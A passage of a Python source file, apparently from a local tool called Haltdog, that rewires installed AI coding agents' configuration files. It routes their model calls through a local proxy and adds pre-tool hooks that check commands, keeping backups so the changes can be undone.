"""Point the AI agents installed on this computer at Haltdog, so nobody has to edit their settings by hand.

Each change is small, made only when the tool is installed, and written down (with a copy of the file it
changed) so `haltdog setup --undo` puts everything back. A tool that already used another address (a company's
gateway, GLM, Kimi) keeps it: Haltdog sends its calls on to there (upstreams.py). Behind a company's proxy each
tool is also told to reach Haltdog directly (NO_PROXY): the proxy can't reach this computer.

* Claude Code: ``~/.claude/settings.json``: ``env.ANTHROPIC_BASE_URL`` and the ``haltdog hook`` PreToolUse hook; and
  ``env.ANTHROPIC_DEFAULT_HAIKU_MODEL``, without which its small background work moves to the main model.
* Codex CLI: ``~/.codex/config.toml``: ``openai_base_url``, and ``base_url`` of the providers set up there;
  ``~/.codex/.env`` for NO_PROXY.
* OpenClaw: ``~/.openclaw/.env``: ``ANTHROPIC_BASE_URL`` and ``OPENAI_BASE_URL`` (its gateway reads them at start).
* Cursor: ``~/.cursor/hooks.json``: the hook for shell commands, MCP calls and files it reads.
* GitHub Copilot CLI: ``~/.copilot/hooks/haltdog.json``: the hook.
* Windsurf: ``~/.codeium/windsurf/hooks.json``: the hook for commands, files it reads and MCP calls (Cascade hooks).
* CodeBuddy and WorkBuddy (Tencent): ``settings.json`` in ``~/.codebuddy`` and ``~/.workbuddy``: the hook, in Claude
  Code's format; ``models.json`` there: the address of each model the person added with a key of their own.
* Gemini CLI and Qwen Code: ``~/.gemini/settings.json`` and ``~/.qwen/settings.json``: the hook. Where their model calls
  can take another address (an API key), adapt.py writes it.
* Hermes Agent: ``~/.hermes/config.yaml``: ``model.base_url``, when it names one. Its shell hooks ask the person to
  approve each program, so Haltdog doesn't add itself there.

Cline is not wired: its hooks are executable files whose input fields are not published in a form Haltdog can
rely on, and its provider address lives in VS Code's own storage. Point Cline's "Base URL" at Haltdog by hand.
"""

from __future__ import annotations

import contextlib
import hashlib
import json
import os
import re
import shlex
import shutil
import sys
import tempfile
import threading
import time
import tomllib
from collections.abc import Iterator
from dataclasses import dataclass
from pathlib import Path
from typing import IO, Any
from urllib.parse import quote, urlsplit

from . import brand, net, upstreams
from .lan import lan_addresses

MANIFEST = "wired.json"
_MANIFEST_LOCK = threading.RLock()  # adapt.py connects tools from a thread of its own
SMALL_VAR = "ANTHROPIC_DEFAULT_HAIKU_MODEL"
SMALL_CLAUDE = "claude-haiku-5-5"  # what Claude Code uses for it by itself (its docs, model-config, 2026-12-25)
DIRECT_FILE = "claude-direct.json"  # settings for one Claude Code session that talks to Anthropic directly
ANTHROPIC = "https://api.anthropic.com"
BUDDIES = {"codebuddy": ("CodeBuddy", ".codebuddy"), "workbuddy": ("WorkBuddy", ".workbuddy")}
# tool -> (its name, the event before a tool runs, what "ten seconds" is there, the files that say it is set up)
HOOK_TOOLS = {"gemini": ("Gemini CLI", "BeforeTool", 10_000, ("settings.json", "oauth_creds.json")),
              "qwen": ("Qwen Code", "PreToolUse", 10, ("settings.json", "oauth_creds.json"))}
HOOK_EVENTS = {name: event for name, event, _, _ in HOOK_TOOLS.values()}
# tool -> (its folder under the home folder, the variable that names another one)
FOLDERS = {"claude-code": (".claude", "CLAUDE_CONFIG_DIR"), "codex": (".codex", "CODEX_HOME"),
           "openclaw": (".openclaw", "OPENCLAW_STATE_DIR"), "cursor": (".cursor", ""), "copilot": (".copilot", "COPILOT_HOME"),
           "windsurf": (".codeium/windsurf", ""), "codebuddy": (".codebuddy", "CODEBUDDY_CONFIG_DIR"),
           "workbuddy": (".workbuddy", ""), "hermes": (".hermes", "HERMES_HOME"),
           "gemini": (".gemini", ""), "qwen": (".qwen", "")}
BUDDY_NAMES = tuple(name for name, _ in BUDDIES.values())
BASH_TOOLS = ("Claude Code", *BUDDY_NAMES)
# Hermes takes no other address for these than their own (it ignores model.base_url, or signs in by itself)
_HERMES_FIXED = {"openrouter", "nous", "openai-codex", "xai-oauth", "copilot", "bedrock", "vertex"}
ADAPT_FILE = "adapt.json"  # tools that setup has no code for (adapt.py)
AUTO_FILE = "auto-connect.json"  # the agent tools discover.py has already tried to connect by itself
THROUGH, COMMANDS = "through", "commands"  # Claude Code: all of it through Haltdog, or only its commands checked


@dataclass
class Change:
    tool: str
    file: str
    what: str
    backup: str | None  # a copy of the file before the change; None when the file is new
    sha: str | None = None  # of the text Haltdog wrote: a file that differs later was changed by someone else
    base: str | None = None  # the Haltdog address written into it
    also: dict[str, str] | None = None  # other variables written into it (NO_PROXY, the Haiku model)
    extra: bool = False  # a second file of the tool, without its address
    mode: str | None = None  # THROUGH or COMMANDS, what Claude Code was connected for


def _sha(text: str) -> str:
    return hashlib.sha256(text.encode("utf-8")).hexdigest()


def hook_command() -> str:
    """How a tool on this computer runs `haltdog hook`: this install's own command, else the one on PATH, else
    this Python."""
    here = Path(sys.executable).parent / (f"{brand.SLUG}.exe" if os.name == "nt" else brand.SLUG)
    exe = str(here) if here.is_file() else shutil.which(brand.SLUG)
    if exe:
        return f"{_plain(exe)} hook"
    return f"{_plain(sys.executable)} -m {brand.SLUG} hook"


_NEEDS_QUOTES = re.compile(r"[^\w@%+=:,.~/\\-]")


def _plain(program: str) -> str:
    """The program as a shell reads it. On Windows a path with a space gets its short name (C:\\Users\\JOSMIT~1\\...): a tool
    may run it in PowerShell, where a quoted path is only a text, or in Git Bash or cmd, where it needs the quotes."""
    if _NEEDS_QUOTES.search(program) and os.name == "nt":
        program = _short_name(program)
    return f'"{program}"' if _NEEDS_QUOTES.search(program) else program


def _short_name(path: str) -> str:
    try:
        import ctypes  # noqa: PLC0415

        ask = ctypes.windll.kernel32.GetShortPathNameW  # type: ignore[attr-defined]
        buffer = ctypes.create_unicode_buffer(1024)
        return buffer.value if 0 < ask(path, buffer, 1024) < 1024 else path
    except (AttributeError, ImportError, OSError):
        return path


def hook_line(tool: str) -> str:
    """`hook_command` as ``tool`` needs it. Claude Code, and the tools made after it, run a hook in Git Bash on Windows,
    which drops the backslashes of a path: C:\\Users\\jo\\haltdog.exe became C:Usersjohaltdog.exe, the hook never ran, and a
    hook that doesn't run lets the call go on. PowerShell reads the other slash as well."""
    command = hook_command()
    return command.replace("\\", "/") if os.name == "nt" and tool in BASH_TOOLS else command


def lost_in_bash(tool: str, command: str) -> bool:
    """A hook line an earlier version wrote on Windows, which Git Bash can't run."""
    return os.name == "nt" and tool in BASH_TOOLS and not command.startswith('"') and "\\" in command


def folder_of(tool: str, home: Path) -> Path:
    """Where ``tool`` keeps its settings: the folder its own variable names (in this terminal, or in the person's shell
    profile), when it is there, else the usual one."""
    usual, var = FOLDERS[tool]
    named = (home == Path.home() and os.environ.get(var) or _profile_value(var, home)) if var else ""
    if named:
        named = re.sub(r"^(?:~|\$HOME|\$\{HOME\})(?=/|$)", lambda _: str(home), named)
        if "$" not in named and Path(named).is_absolute() and Path(named).is_dir():
            return Path(named)
    return home / usual


def detect(home: Path) -> list[str]:
    """The agent tools installed for this user."""
    found = [tool for tool in FOLDERS if tool not in ("hermes", *HOOK_TOOLS) and folder_of(tool, home).is_dir()]
    # other programs keep things in ~/.gemini too (Antigravity)
    found += [tool for tool, (_, _, _, files) in HOOK_TOOLS.items() if any((home / FOLDERS[tool][0] / f).is_file() for f in files)]
    if (folder_of("hermes", home) / "config.yaml").is_file():
        found.append("hermes")
    if (home / ".ollama").is_dir() or shutil.which("ollama"):
        found.append("ollama")
    return found


# Cursor hooks Haltdog registers: shell commands, MCP calls, and files the agent reads (a private key read is
# handed to the model, AUD-14)
CURSOR_EVENTS = ("beforeShellExecution", "beforeMCPExecution", "beforeReadFile")
# Windsurf's Cascade hooks Haltdog registers (E3): commands, files it reads, MCP calls
WINDSURF_EVENTS = ("pre_run_command", "pre_read_code", "pre_mcp_tool_use")


def _windsurf_hook(command: str) -> dict[str, Any]:
    """One Cascade hook entry. On Windows Cascade runs ``powershell -Command``, where a quoted path is only a
    string: ``& "C:\\Program Files\\...\\haltdog.exe" hook`` runs it."""
    entry: dict[str, Any] = {"command": command, "show_output": False}
    if os.name == "nt":
        entry["powershell"] = f"& {command}" if command.startswith('"') else command
    return entry


class Wiring:
    def __init__(self, home: Path, data_dir: Path, base_url: str, *, machine: str = "",
                 providers: dict[str, Any] | None = None) -> None:
        from .config import DEFAULT_PROVIDERS

        self.home = home
        self.data_dir = data_dir
        self.base = base_url.rstrip("/")
        self.machine = machine
        self.here = urlsplit(self.base).hostname in upstreams.LOOPBACK  # not `join`: Haltdog runs on this computer
        self.configured = {**DEFAULT_PROVIDERS, **(providers or {})}
        self.bases = _bases(data_dir) | {self.base}
        self.stamp = time.strftime("%Y%m%d-%H%M%S")
        self.changes: list[Change] = []
        self.notes: list[str] = []
        self.tips: list[str] = []  # good to know about what was connected; nothing is wrong
        self.auto = False  # nobody asked for this run: what the person took out of Haltdog's way stays out
        self.folders: dict[str, Path] = {}  # another folder of a tool than its main one, while that is connected
        self.mode: str | None = None  # THROUGH or COMMANDS, chosen for Claude Code now; None keeps the choice made before

    # ------------------------------------------------------------------ helpers
    def _backup(self, path: Path) -> str | None:
        if not path.exists():
            return None
        try:
            inside = path.relative_to(self.home)
        except ValueError:  # a folder the tool's own variable names
            inside = Path("elsewhere", *path.parts[1:])
        dest = self.data_dir / "backups" / self.stamp / inside
        n = 1
        while dest.exists():  # two runs within one second keep both copies (the first is how it was before)
            dest = dest.with_name(f"{path.name}.{n}")
            n += 1
        dest.parent.mkdir(parents=True, exist_ok=True)
        shutil.copy2(path, dest)
        return str(dest)

    def _write(self, tool: str, path: Path, text: str, what: str, *, also: dict[str, str] | None = None,
               extra: bool = False, mode: str | None = None) -> None:
        old = path.read_text(encoding="utf-8") if path.exists() else None
        if old == text and mode in (None, claude_mode(self.data_dir, path)):
            return
        backup = self._backup(path)
        path.parent.mkdir(parents=True, exist_ok=True)
        _atomic_write(path, text)
        self.changes.append(Change(tool, str(path), what, backup, _sha(text), self.base, also or None,
                                   extra or bool(self.folders), mode))

    def folder(self, tool: str) -> Path:
        return self.folders.get(tool) or folder_of(tool, self.home)

    def _json(self, path: Path) -> dict[str, Any] | None:
        if not path.exists():
            return {}
        try:
            data = json.loads(path.read_text(encoding="utf-8"))
        except (OSError, ValueError):
            self.notes.append(f"{path} is not plain JSON, so it was left as it is.")
            return None
        return data if isinstance(data, dict) else None

    def url(self, route: str, agent: str | None = None) -> str:
        """The address an agent uses; tools that cannot send a header carry their name in it."""
        return f"{self.base}/as/{quote(agent, safe='')}{route}" if agent else f"{self.base}{route}"

    @property
    def providers(self) -> dict[str, Any]:
        return {**self.configured, **upstreams.load(self.data_dir)}

    def _enters(self, url: str) -> str | None:
        """The route of an address that already goes to Haltdog ("/anthropic"), else None."""
        parts = urlsplit(url)
        same = self.here and bool(parts.hostname) and parts.port == urlsplit(self.base).port and (
            parts.hostname in upstreams.LOOPBACK or parts.hostname in lan_addresses())
        if not same and not _ours_url(url, self.bases):  # kept as an address of its own, it would call itself
            return None
        return re.sub(r"^/as/[^/]+(?:/project/[^/]+)?", "", parts.path.rstrip("/")) or "/"

    def _route(self, tool: str, now: str | None, protocol: str, default: str) -> str | None:
        """Where the tool's calls enter Haltdog so that they go on to the address it uses ``now``: ``default``, the
        model maker's own, unless it was pointed elsewhere. None when they can't be sent on to there; the tool is
        then left as it is, and a note says why."""
        now = (now or "").strip()
        try:
            already = self._enters(now)
        except ValueError:
            already = None
        if already is not None:
            return already if already.split("/")[1] in self.providers else default
        if not now:
            return default
        if upstreams.keepable(now):
            if self.here:
                return upstreams.keep(self.data_dir, now, protocol, self.providers)
            route = upstreams.find(now, protocol, self.configured)
            if route:
                return route
            where = f"add {now} under `providers` in haltdog.yaml on that computer and point {tool} at it"
        else:
            where = "add its address under `providers` in haltdog.yaml and point the tool at it"
        self.notes.append(f"{tool} was left as it is: it uses its own address, which {brand.NAME} can't take over by "
                          f"itself. To send it through {brand.NAME}, {where}.")
        return None

    def _no_proxy(self, own: dict[str, Any]) -> dict[str, str]:
        """The NO_PROXY a tool needs to reach Haltdog and not a company's proxy; empty when it is fine as it is."""
        value = net.no_proxy_for(self.base, os.environ, {k: str(v) for k, v in own.items() if v})
        return {"NO_PROXY": value} if value else {}

    def small_model(self, env: dict[str, Any]) -> dict[str, str]:
        """Claude Code signed in with a claude.ai plan and sent anywhere but api.anthropic.com runs its small background
        work (session titles, reading a web page for an answer) on the main model, which uses up the plan many times
        faster. Naming the Haiku model keeps it where it was. A model the person named is left alone."""
        mine = _wrote(self.data_dir, self.folder("claude-code") / "settings.json").get(SMALL_VAR, set())
        named, older = (env.get(v) or shell_value(v, self.home) for v in (SMALL_VAR, "ANTHROPIC_SMALL_FAST_MODEL"))
        if older or (named and named not in mine) or _cloud(env) or not self.to_anthropic(env.get("ANTHROPIC_BASE_URL")):
            return {}
        return {SMALL_VAR: SMALL_CLAUDE}

    def _cloud_address(self, env: dict[str, Any], cloud: str) -> dict[str, str]:
        """The variable that sends Claude Code's calls to a cloud's own service through Haltdog, and on to where they
        went before; {} when they would not get there that way."""
        def of(var: str) -> str:
            return str(env.get(var) or shell_value(var, self.home) or "").strip()

        def on(var: str) -> bool:
            return of(var).lower() not in ("", "0", "false")

        if cloud == "Amazon Bedrock":
            # a call signed with AWS keys is made out to the address it goes to: only a Bedrock API key, or a gateway
            # that signs the calls itself, works with Haltdog in between
            if on("CLAUDE_CODE_USE_MANTLE") or of("ANTHROPIC_SMALL_FAST_MODEL_AWS_REGION") or not (
                    of("AWS_BEARER_TOKEN_BEDROCK") or on("CLAUDE_CODE_SKIP_BEDROCK_AUTH")):
                return {}
            var, region = "ANTHROPIC_BEDROCK_BASE_URL", of("AWS_REGION") or of("AWS_DEFAULT_REGION")
            if not region and not (self.home / ".aws").exists():
                region = "us-east-1"  # Claude Code's own default; a profile in ~/.aws may name another, not read here
            url = f"https://bedrock-runtime.{region}.amazonaws.com" if _REGION.fullmatch(region) else ""
        elif cloud == "Google Cloud":
            if any(k.startswith("VERTEX_REGION_CLAUDE_") for k in (*env, *os.environ)):
                return {}  # models at several places, each with an address of its own
            var, region = "ANTHROPIC_VERTEX_BASE_URL", of("CLOUD_ML_REGION") or "us-east5"
            host = {"global": "aiplatform", "us": "aiplatform.us.rep", "eu": "aiplatform.eu.rep"}.get(region, f"{region}-aiplatform")
            url = f"https://{host}.googleapis.com/v1" if _REGION.fullmatch(region) else ""
        else:
            return {}
        now = of(var) or url
        if not now:
            return {}
        route = self._route("Claude Code", now, "anthropic", "")
        return {var: self.url(route)} if route else {}

    def to_anthropic(self, url: Any) -> bool:
        """Whether calls to this Haltdog address go on to Anthropic itself."""
        route = self._enters(str(url or "")) or ""
        p = self.providers.get(route.split("/")[1]) if route.count("/") else None
        return p is not None and urlsplit(p.base_url).netloc == urlsplit(ANTHROPIC).netloc

    def _direct_session(self) -> None:
        """Remote Control works only in a session that talks to Anthropic directly: a settings file for starting one."""
        path = self.data_dir / DIRECT_FILE
        self.data_dir.mkdir(parents=True, exist_ok=True)
        _atomic_write(path, json.dumps({"env": {"ANTHROPIC_BASE_URL": ANTHROPIC}}, indent=2) + "\n")
        self.tips.append(f"Claude Code's Remote Control works only in a session that talks to Anthropic directly. To "
                         f"start one: {direct_command(self.data_dir)}. Its commands are still checked; budgets and "
                         f"loop stops don't cover it. For every session: turn off \"Model calls too\" for Claude Code "
                         f"on the dashboard's Connect page.")

    def _onward(self, route: str, default: str) -> str:
        """" and on to open.bigmodel.cn, as before" for a route that keeps the tool's own address."""
        p = self.providers.get(route.split("/")[1]) if route != default else None
        return f" and on to {urlsplit(p.base_url).netloc}, as before" if p else ""

    # ------------------------------------------------------------------ tools
    def claude_code(self) -> None:
        path = self.folder("claude-code") / "settings.json"
        data = self._json(path)
        if data is None:
            return
        env = data.setdefault("env", {}) if isinstance(data.get("env", {}), dict) else None
        if env is None:
            self.notes.append(f"{path}: 'env' is not a mapping, so it was left as it is.")
            return
        if (self.mode or claude_mode(self.data_dir, path)) == COMMANDS:
            self._claude_commands(path, data)
            return
        now = env.get("ANTHROPIC_BASE_URL") or shell_value("ANTHROPIC_BASE_URL", self.home)
        route = self._route("Claude Code", now, "anthropic", "/anthropic")
        if route is None:
            return
        env["ANTHROPIC_BASE_URL"] = self.url(route)
        also = {**self._no_proxy(env), **self.small_model(env)}
        cloud = _cloud(env)
        through = self._cloud_address(env, cloud) if cloud else {}
        also.update(through)
        env.update(also)
        if cloud and not through:
            why = _CLOUD_NEEDS.get(cloud, "")
            self.notes.append(f"Claude Code uses {cloud}, which {brand.NAME} does not sit in front of: its commands are "
                              f"checked before they run, but budgets and loop stops don't cover its model calls.{why}")
        if self.machine:
            lines = [ln for ln in str(env.get("ANTHROPIC_CUSTOM_HEADERS") or "").splitlines()
                     if ln.strip() and not ln.lower().startswith(f"{brand.HEADER_PREFIX}machine:")]
            env["ANTHROPIC_CUSTOM_HEADERS"] = "\n".join([*lines, f"{brand.HEADER_PREFIX}machine: {self.machine}"])
        self._claude_hooks(data)
        self._write("Claude Code", path, json.dumps(data, indent=2, ensure_ascii=False) + "\n",
                    f"calls go through {self.base}{self._onward(route, '/anthropic')}; dangerous commands are "
                    f"checked before they run (from the "
                    f"next session you start: one already open keeps going direct until you restart it)", also=also,
                    mode=THROUGH)
        if self.to_anthropic(env["ANTHROPIC_BASE_URL"]) and not cloud and any(c.tool == "Claude Code" for c in self.changes):
            self._direct_session()

    def _claude_hooks(self, data: dict[str, Any]) -> None:
        hooks = data.setdefault("hooks", {})
        pre = hooks.setdefault("PreToolUse", []) if isinstance(hooks, dict) else None
        if isinstance(pre, list) and not _refresh_hooks(pre, hook_line("Claude Code")):
            pre.append({"matcher": "*", "hooks": [{"type": "command", "command": hook_line("Claude Code"), "timeout": 10}]})
        add_session_start(hooks)

    def _claude_commands(self, path: Path, data: dict[str, Any]) -> None:
        """Only the hook: Claude Code's commands are checked and its model calls go where they went before Haltdog. Its
        Remote Control works only that way."""
        _env_out(data, _before(self.data_dir, path), self.bases, _wrote(self.data_dir, path))
        self._claude_hooks(data)
        self._write("Claude Code", path, json.dumps(data, indent=2, ensure_ascii=False) + "\n",
                    f"dangerous commands are checked before they run; its model calls don't go through {brand.NAME}, as "
                    f"you chose (from the next session you start)", mode=COMMANDS)

    def codex(self) -> None:
        path = self.folder("codex") / "config.toml"
        text = path.read_text(encoding="utf-8") if path.exists() else ""
        names, active = codex_addresses(text)
        routes = {name: self._route("Codex CLI", names[name], "openai", "/openai/v1") for name in names}
        if routes[active] is None:
            return  # the provider it uses can't be kept, so nothing is said to be covered
        for name, route in routes.items():
            if name and route:
                text = _codex_provider(text, name, self.url(route, "Codex CLI"))
        line = f'openai_base_url = "{self.url(routes[""] or "/openai/v1", "Codex CLI")}"'
        top_end = re.search(r"^\s*\[", text, re.M)
        head, rest = (text[:top_end.start()], text[top_end.start():]) if top_end else (text, "")
        if re.search(r"^\s*openai_base_url\s*=", head, re.M):
            head = re.sub(r"^\s*openai_base_url\s*=.*$", line, head, count=1, flags=re.M)
        else:
            head = line + "\n" + head
        dotenv = path.with_name(".env")
        own = dotenv.read_text(encoding="utf-8") if dotenv.exists() else ""
        also = self._no_proxy({v: _dotenv_value(own, v) for v in _PROXY_VARS})
        if also:  # Codex reads this file at start, over what the terminal sets
            self._write("Codex CLI", dotenv, _dotenv_set(own, "NO_PROXY", also["NO_PROXY"]),
                        f"reaches {self.base} directly, not by way of the proxy", also=also, extra=True)
        self._write("Codex CLI", path, head + rest, f"calls go through {self.base}"
                    f"{self._onward(routes[active] or '', '/openai/v1')} from the next time you start it")

    def openclaw(self) -> None:
        path = self.folder("openclaw") / ".env"
        text = path.read_text(encoding="utf-8") if path.exists() else ""
        onward = ""
        for var, protocol, default in (("ANTHROPIC_BASE_URL", "anthropic", "/anthropic"),
                                       ("OPENAI_BASE_URL", "openai", "/openai/v1")):
            route = self._route("OpenClaw", _dotenv_value(text, var), protocol, default)
            if route is None:
                return
            onward = onward or self._onward(route, default)
            text = _dotenv_set(text, var, self.url(route, "OpenClaw"))
        also = self._no_proxy({v: _dotenv_value(text, v) for v in _PROXY_VARS})
        if also:
            text = _dotenv_set(text, "NO_PROXY", also["NO_PROXY"])
        self._write("OpenClaw", path, text, f"calls go through {self.base}{onward} the next time its gateway starts",
                    also=also)

    def cursor(self) -> None:
        path = self.home / ".cursor" / "hooks.json"
        data = self._json(path)
        if data is None:
            return
        data.setdefault("version", 1)
        hooks = data.setdefault("hooks", {})
        if not isinstance(hooks, dict):
            return
        for event in CURSOR_EVENTS:
            entries = hooks.setdefault(event, [])
            if isinstance(entries, list) and not _refresh_hooks([{"hooks": entries}], hook_command()):
                entries.append({"command": hook_command(), "timeout": 10})
        self._write("Cursor", path, json.dumps(data, indent=2) + "\n",
                    "shell commands, MCP calls and the files it reads are checked")

    def windsurf(self) -> None:
        path = self.home / ".codeium" / "windsurf" / "hooks.json"
        data = self._json(path)
        if data is None:
            return
        hooks = data.setdefault("hooks", {})
        if not isinstance(hooks, dict):
            self.notes.append(f"{path}: 'hooks' is not a mapping, so it was left as it is.")
            return
        for event in WINDSURF_EVENTS:
            entries = hooks.setdefault(event, [])
            if isinstance(entries, list) and not _refresh_hooks([{"hooks": entries}], hook_command()):
                entries.append(_windsurf_hook(hook_command()))
        self._write("Windsurf", path, json.dumps(data, indent=2, ensure_ascii=False) + "\n",
                    "commands, MCP calls and the files Cascade reads are checked")

    def copilot(self) -> None:
        path = self.folder("copilot") / "hooks" / "haltdog.json"
        data = {"version": 1, "hooks": {"preToolUse": [{"type": "command", "command": hook_command(), "timeoutSec": 10}]}}
        self._write("Copilot CLI", path, json.dumps(data, indent=2) + "\n", "tool calls are checked")

    def tool_hook(self, slug: str) -> None:
        """Gemini CLI or Qwen Code: the hook before each tool. With a sign-in instead of a key their model calls can't be
        sent another way, and this checks their commands all the same; an address of theirs is adapt.py's work."""
        name, event, wait, _ = HOOK_TOOLS[slug]
        path = self.folder(slug) / "settings.json"
        data = self._json(path)
        if data is None:
            return
        hooks = data.setdefault("hooks", {})
        before = hooks.setdefault(event, []) if isinstance(hooks, dict) else None
        if not isinstance(before, list):
            self.notes.append(f"{path}: 'hooks' is not in the form {name} reads, so it was left as it is.")
            return
        if not _refresh_hooks(before, hook_command()):
            line = {"type": "command", "name": brand.SLUG, "command": hook_command(), "timeout": wait}
            if os.name == "nt" and slug == "qwen":
                line["shell"] = "powershell"  # else it is whichever shell Qwen Code was started in
            before.append({"matcher": ".*", "hooks": [line]})
        self._write(name, path, json.dumps(data, indent=2, ensure_ascii=False) + "\n",
                    "its commands are checked before they run (from the next time you start it)")

    def buddy(self, slug: str) -> None:
        """CodeBuddy or WorkBuddy: the hook, and the models the person added with their own key. The models that come with
        them are Tencent's, reached through its own servers."""
        tool = BUDDIES[slug][0]
        path = self.folder(slug) / "settings.json"
        data = self._json(path)
        if data is None:
            return
        hooks = data.setdefault("hooks", {})
        pre = hooks.setdefault("PreToolUse", []) if isinstance(hooks, dict) else None
        if not isinstance(pre, list):
            self.notes.append(f"{path}: 'hooks' is not in the form {tool} reads, so it was left as it is.")
            return
        if not _refresh_hooks(pre, hook_line(tool)):
            pre.append({"matcher": "*", "hooks": [{"type": "command", "command": hook_line(tool), "timeout": 10}]})
        routed = self.buddy_models(slug)
        env = data.get("env") if isinstance(data.get("env"), dict) else {}
        also = self._no_proxy(env) if routed else {}
        if also:
            data["env"] = {**env, **also}
        self._write(tool, path, json.dumps(data, indent=2, ensure_ascii=False) + "\n",
                    "dangerous commands are checked before they run" + (
                        f"; the models you added with your own key go through {self.base}" if routed else "")
                    + " (from the next time you open it)", also=also)

    def buddy_models(self, slug: str) -> bool:
        """Send the models the person added through Haltdog. True when at least one goes there."""
        tool = BUDDIES[slug][0]
        path = self.folder(slug) / "models.json"
        data = _load_json(path)
        handled = _wrote(self.data_dir, path)
        also: dict[str, str] = {}
        routed = False
        for m in _models(data):
            url, key = m["url"], str(m.get("id") or m["url"])
            if self._enters_safe(url):
                routed = True
                continue
            if self.auto and key in handled:
                continue
            address, tail = _split_call(url)
            before = len(self.notes)
            route = self._route(tool, address, "openai", "/openai/v1")
            if route is None:
                if self.notes[-1] in self.notes[:before]:
                    self.notes.pop()  # once, not for every model at that address
                continue
            m["url"] = self.url(route, tool) + tail
            also[key] = url
            routed = True
        if also:
            self._write(tool, path, json.dumps(data, indent=2, ensure_ascii=False) + "\n",
                        f"{len(also)} model{'s' if len(also) != 1 else ''} you added go through {self.base}",
                        also=also, extra=True)
        return routed

    def _enters_safe(self, url: str) -> bool:
        try:
            return self._enters(url) is not None
        except ValueError:
            return False

    def hermes(self) -> None:
        path = self.folder("hermes") / "config.yaml"
        text = path.read_text(encoding="utf-8")
        provider, url = hermes_address(text)
        if not url or provider in _HERMES_FIXED:
            self.notes.append(f"Hermes Agent was left as it is: its settings name no address of a model service that "
                              f"{brand.NAME} can take over. To send it through {brand.NAME}, set `base_url` under "
                              f"`model` in {path} to its service's address, then connect it again.")
            return
        protocol = "anthropic" if urlsplit(url).path.rstrip("/").endswith("/anthropic") else "openai"
        route = self._route("Hermes Agent", url, protocol, "/anthropic" if protocol == "anthropic" else "/openai/v1")
        if route is None:
            return
        new = _hermes_set(text, self.url(route, "Hermes Agent"))
        if new is None:
            self.notes.append(f"{path} is written in a way {brand.NAME} can't change safely, so it was left as it is.")
            return
        self._write("Hermes Agent", path, new, f"calls go through {self.base}"
                    f"{self._onward(route, '/openai/v1')} from the next time you start it")

    # ------------------------------------------------------------------ all of them
    def run(self, tools: list[str] | None = None) -> list[Change]:
        given = tools
        tools = detect(self.home) if tools is None else tools
        steps = {"claude-code": self.claude_code, "codex": self.codex, "openclaw": self.openclaw,
                 "cursor": self.cursor, "copilot": self.copilot, "windsurf": self.windsurf,
                 "codebuddy": lambda: self.buddy("codebuddy"), "workbuddy": lambda: self.buddy("workbuddy"),
                 "hermes": self.hermes, "gemini": lambda: self.tool_hook("gemini"), "qwen": lambda: self.tool_hook("qwen")}
        for tool in tools:
            step = steps.get(tool)
            if step is None:
                continue
            try:
                step()
            except OSError as exc:
                self.notes.append(f"{tool}: could not change its settings ({exc}).")
        if given is None:
            for tool, folder in other_folders(self.home).items():
                self.also_in(tool, folder, steps[tool])
        if "ollama" in tools:
            self.notes.append("Ollama: apps that use it reach it through "
                              f"{self.base}/ollama once they point there (Ollama itself is left as it is).")
        self._save()
        return self.changes

    def also_in(self, tool: str, folders: list[Path], step: Any) -> None:
        """The same tool with settings in another folder (a second account, say): connected too, and put back by undo.
        The self-check looks at the main one."""
        for folder in folders:
            self.folders = {tool: folder}
            try:
                step()
            except OSError as exc:
                self.notes.append(f"{folder}: could not be changed ({exc}).")
            finally:
                self.folders = {}

    def connect_folder(self, tool: str, folder: Path) -> list[Change]:
        """Connect only the settings ``tool`` keeps in ``folder``."""
        step = {"claude-code": self.claude_code, "codex": self.codex, "openclaw": self.openclaw, "copilot": self.copilot,
                "codebuddy": lambda: self.buddy("codebuddy"), "hermes": self.hermes}[tool]
        self.also_in(tool, [folder], step)
        self._save()
        return self.changes

    def _save(self) -> None:
        if not self.changes:
            return
        path = self.data_dir / MANIFEST
        with _MANIFEST_LOCK:
            try:
                old = json.loads(path.read_text(encoding="utf-8"))
            except (OSError, ValueError):
                old = []
            old = old if isinstance(old, list) else []
            self.data_dir.mkdir(parents=True, exist_ok=True)
            _atomic_write(path, json.dumps(old + [c.__dict__ for c in self.changes], indent=2))


# Claude Code set to use a cloud's own service takes no notice of ANTHROPIC_BASE_URL
_CLOUDS = {"CLAUDE_CODE_USE_BEDROCK": "Amazon Bedrock", "CLAUDE_CODE_USE_VERTEX": "Google Cloud",
           "CLAUDE_CODE_USE_FOUNDRY": "Microsoft Foundry"}
_CLOUD_NEEDS = {
    "Amazon Bedrock": f" With a Bedrock API key (AWS_BEARER_TOKEN_BEDROCK) and AWS_REGION in its settings, {brand.NAME} "
                      f"can sit in front: run `{brand.SLUG} setup` again then."}
_REGION = re.compile(r"[a-z][a-z0-9-]*")
_PROXY_VARS = tuple(w for v in ("HTTPS_PROXY", "HTTP_PROXY", "ALL_PROXY", "NO_PROXY") for w in (v, v.lower()))
_PROFILES = (".zshenv", ".zprofile", ".zshrc", ".bash_profile", ".bash_login", ".profile", ".bashrc",
             ".config/fish/config.fish")


def _cloud(env: dict[str, Any]) -> str | None:
    """The cloud whose own service Claude Code is set to use, if any."""
    return next((name for var, name in _CLOUDS.items()
                 if str(env.get(var) or os.environ.get(var) or "0").lower() not in ("0", "false", "")), None)


def direct_command(data_dir: Path) -> str:
    """How to start a Claude Code session that can use Remote Control."""
    path, home = str(data_dir / DIRECT_FILE), str(Path.home())
    if os.name == "nt":
        path = f'"{path}"' if " " in path else path
    elif path.startswith(home + os.sep) and shell_quote(path) == path:
        path = "~" + path[len(home):]
    else:
        path = shell_quote(path)
    return f"claude --settings {path} --remote-control"


def _rows(data_dir: Path, file: Path | str) -> list[dict[str, Any]]:
    """What `setup`, `join` or the dashboard did to ``file``, oldest first."""
    try:
        rows = json.loads((data_dir / MANIFEST).read_text(encoding="utf-8"))
    except (OSError, ValueError):
        return []
    return [r for r in rows if isinstance(r, dict) and r.get("file") == str(file)] if isinstance(rows, list) else []


def claude_mode(data_dir: Path, file: Path | str) -> str:
    """What the person last chose for Claude Code: THROUGH, or COMMANDS for its commands alone."""
    return next((r["mode"] for r in reversed(_rows(data_dir, file)) if r.get("mode")), THROUGH)


def _before(data_dir: Path, file: Path | str) -> dict[str, Any]:
    """A JSON settings file as it was before Haltdog first changed it ({} when there was none)."""
    first = next(iter(_rows(data_dir, file)), {})
    try:
        data = json.loads(Path(first["backup"]).read_text(encoding="utf-8")) if first.get("backup") else {}
    except (OSError, ValueError):
        data = {}
    return data if isinstance(data, dict) else {}


def _wrote(data_dir: Path, file: Path | str) -> dict[str, set[str]]:
